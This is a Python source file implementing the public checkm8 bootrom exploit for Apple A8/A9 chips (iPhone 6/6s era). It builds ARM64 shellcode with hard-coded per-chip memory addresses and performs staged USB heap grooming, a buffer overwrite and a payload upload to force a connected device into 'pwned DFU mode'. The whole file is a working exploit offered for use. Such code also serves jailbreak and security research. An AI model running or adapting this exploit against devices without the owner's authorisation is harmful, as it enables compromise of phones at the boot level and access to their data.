"""checkm8 for the A8 and A9. Based on King (pgarba) and ipwndfu (axi0mX)."""
import struct
import time
from pathlib import Path
from typing import List

import usb.core

from dfu import DFU, DFU_PRODUCT_ID, DFU_VENDOR_ID

PAYLOAD_OFFSET_ARM64 = 384
PAYLOAD_SIZE_ARM64 = 576

SHELLCODE = Path(__file__).resolve().parents[1] / "shellcode"


def _acquire_with_wait(d: DFU, timeout: float = 6.0, settle: float = 0.05) -> bool:
    """Acquire the device once it is back on the bus. Returns False after the timeout."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if usb.core.find(idVendor=DFU_VENDOR_ID, idProduct=DFU_PRODUCT_ID) is not None:
            if d.acquire_device(silent=True):
                return True
        time.sleep(settle)
    return False


def asm_arm64_branch(src: int, dest: int) -> bytes:
    """Generate an ARM64 branch instruction from src to dest."""
    if src > dest:
        value = 0x18000000 - (src - dest) // 4
    else:
        value = 0x14000000 + (dest - src) // 4
    return struct.pack('<I', value & 0xFFFFFFFF)


def asm_arm64_x7_trampoline(dest: int) -> bytes:
    """Generate LDR X7, [PC, #offset]; BR X7 trampoline."""
    trampoline = bytes([0x47, 0x00, 0x00, 0x58, 0xE0, 0x00, 0x1F, 0xD6])
    trampoline += struct.pack('<Q', dest)
    return trampoline


def prepare_shellcode(name: str, constants: List[int]) -> bytes:
    """A shellcode binary with its last words, 0xBAD00001 and up, replaced by the constants."""
    shellcode = (SHELLCODE / f"{name}.bin").read_bytes()
    words = f"<{len(constants)}Q"
    code, old = shellcode[:-struct.calcsize(words)], shellcode[-struct.calcsize(words):]
    assert struct.unpack(words, old) == tuple(0xBAD00001 + i for i in range(len(constants)))
    return code + struct.pack(words, *constants)


def get_t7000_shellcode() -> bytes:
    """Generate shellcode for T7000 (e.g. iPhone 6)."""
    constants_usb = [
        0x180380000,         # LOAD_ADDRESS
        0x6578656365786563,  # EXEC_MAGIC
        0x646F6E65646F6E65,  # DONE_MAGIC
        0x6D656D636D656D63,  # MEMC_MAGIC
        0x6D656D736D656D73,  # MEMS_MAGIC
        0x10000EBB4,         # USB_CORE_DO_IO
    ]

    constants_checkm8 = [
        0x180088760,          # gUSBDescriptors
        0x1800888C8,          # gUSBSerialNumber
        0x10000E074,          # usb_create_string_descriptor
        0x18008062A,          # gUSBSRNMStringDescriptor
        0x1800E0C00,          # PAYLOAD_DEST
        PAYLOAD_OFFSET_ARM64, # PAYLOAD_OFFSET
        PAYLOAD_SIZE_ARM64,   # PAYLOAD_SIZE
        0x180088878,          # PAYLOAD_PTR
    ]

    handler = asm_arm64_x7_trampoline(0x10000EEE4)
    handler += asm_arm64_branch(0x10, 0x0)
    usb_handler = prepare_shellcode("usb_0xA1_2_arm64", constants_usb)
    handler += usb_handler[4:]

    shellcode = prepare_shellcode("checkm8_nopaddingcorruption_arm64", constants_checkm8)
    assert len(handler) <= PAYLOAD_SIZE_ARM64
    assert len(shellcode) <= PAYLOAD_OFFSET_ARM64

    shellcode += b'\x00' * (PAYLOAD_OFFSET_ARM64 - len(shellcode))
    shellcode += handler

    print("[*] Shellcode generated ...")
    return shellcode


def get_s8000_shellcode() -> bytes:
    """Generate shellcode for S8000 (e.g. iPhone 6s)."""
    constants_usb = [
        0x180380000,         # LOAD_ADDRESS
        0x6578656365786563,  # EXEC_MAGIC
        0x646F6E65646F6E65,  # DONE_MAGIC
        0x6D656D636D656D63,  # MEMC_MAGIC
        0x6D656D736D656D73,  # MEMS_MAGIC
        0x10000EE78,         # USB_CORE_DO_IO
    ]

    constants_checkm8 = [
        0x1800877E0,          # gUSBDescriptors
        0x180087958,          # gUSBSerialNumber
        0x10000E354,          # usb_create_string_descriptor
        0x1800807DA,          # gUSBSRNMStringDescriptor
        0x1800E0C00,          # PAYLOAD_DEST
        PAYLOAD_OFFSET_ARM64, # PAYLOAD_OFFSET
        PAYLOAD_SIZE_ARM64,   # PAYLOAD_SIZE
        0x1800878F8,          # PAYLOAD_PTR
    ]

    handler = asm_arm64_x7_trampoline(0x10000F1B0)
    handler += asm_arm64_branch(0x10, 0x0)
    usb_handler = prepare_shellcode("usb_0xA1_2_arm64", constants_usb)
    handler += usb_handler[4:]

    shellcode = prepare_shellcode("checkm8_nopaddingcorruption_arm64", constants_checkm8)
    assert len(handler) <= PAYLOAD_SIZE_ARM64
    assert len(shellcode) <= PAYLOAD_OFFSET_ARM64

    shellcode += b'\x00' * (PAYLOAD_OFFSET_ARM64 - len(shellcode))
    shellcode += handler

    print("[*] Shellcode generated ...")
    return shellcode


def checkm8_a8_a9():
    """
    Run checkm8 on an A8 or A9 (T7000, S8000, S8003) in DFU mode.
    """
    d = DFU()
    if not d.acquire_device():
        print("[!] Failed to find device!")
        return

    if d.is_exploited():
        print("[!] Device is already exploited! Aborting!")
        d.release_device()
        return

    serial = d.serial_number
    shellcode = b''
    if "CPID:7000 CPRV:11" in serial:
        shellcode = get_t7000_shellcode()
    elif "CPID:8000 CPRV:20" in serial or "CPID:8003 CPRV:01" in serial:
        shellcode = get_s8000_shellcode()

    print("[*] stage 1, heap grooming ...")
    d.stall()
    d.usb_req_leak()
    for _ in range(40):
        d.no_leak()
    d.usb_reset()
    d.release_device()

    print("[*] stage 2, usb setup, send 0x800 of 'A', sends no data")
    if not _acquire_with_wait(d):
        print("[!] Device did not re-enumerate for stage 2; aborting this attempt.")
        return
    d.libusb1_async_ctrl_transfer(0x21, 1, 0, 0, b'A' * 0x800, 0.0001)
    padding = b'\x00' * (0x400 + 0x80 + 0x80)
    d.send_data_no_error(padding, len(padding))
    d.libusb1_no_error_ctrl_transfer(0x21, 4, 0, 0, 0, 0)
    d.release_device()

    time.sleep(0.5)

    print("[*] stage 3, exploit")
    if not _acquire_with_wait(d):
        print("[!] Device did not re-enumerate for stage 3; aborting this attempt.")
        return
    d.usb_req_stall()
    d.usb_req_leak()
    d.usb_req_leak()
    d.usb_req_leak()

    overwrite = struct.pack('<6Q', 0, 0, 0, 0, 0x180380000, 0)
    d.send_data_no_error(overwrite, len(overwrite))

    for i in range(0, len(shellcode), 0x800):
        chunk_size = min(0x800, len(shellcode) - i)
        try:
            d._device.ctrl_transfer(
                0x21, 1, 0, 0, shellcode[i:i + chunk_size], timeout=100
            )
        except Exception:
            pass

    time.sleep(0.5)
    d.usb_reset()
    d.release_device()

    time.sleep(0.5)

    _acquire_with_wait(d)
    if d.is_exploited():
        print("[!] Device is now in pwned DFU Mode! :D")
    else:
        print("[!] Exploit failed! :(")
    d.release_device()
